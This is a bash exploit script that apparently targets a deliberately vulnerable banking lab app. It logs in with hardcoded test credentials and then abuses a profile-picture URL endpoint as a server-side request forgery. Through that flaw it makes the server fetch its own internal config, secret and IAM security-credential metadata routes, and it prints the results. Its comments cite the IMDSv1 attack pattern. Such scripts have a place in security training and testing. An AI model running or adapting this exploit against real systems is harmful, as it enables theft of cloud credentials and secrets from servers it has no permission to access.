#!/usr/bin/env bash
# SSRF -> cloud-metadata credential theft (mirrors the real-world IMDSv1 attack pattern,
# e.g. the 2019 Capital One breach). Uses the app's own SSRF-vulnerable endpoint
# (/upload_profile_picture_url, no URL allowlist) to make the *server* fetch its own
# loopback-only internal routes, bypassing the loopback guard since the request
# genuinely originates from 127.0.0.1 inside the container.
TARGET=${1:-192.0.2.141}
echo "[SSRF-CloudMetadata] Getting auth token..."
TOKEN=$(curl -s -X POST http://$TARGET:8083/login -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

INTERNAL_TARGETS=(
  "http://localhost:5000/internal/config.json"
  "http://localhost:5000/internal/secret"
  "http://localhost:5000/latest/meta-data/"
  "http://localhost:5000/latest/meta-data/iam/security-credentials/"
  "http://localhost:5000/latest/meta-data/iam/security-credentials/vulnbank-role"
)

for url in "${INTERNAL_TARGETS[@]}"; do
  curl -s --max-time 15 -X POST "http://$TARGET:8083/upload_profile_picture_url" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"image_url\":\"$url\"}" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d)" 2>/dev/null | head -3
done
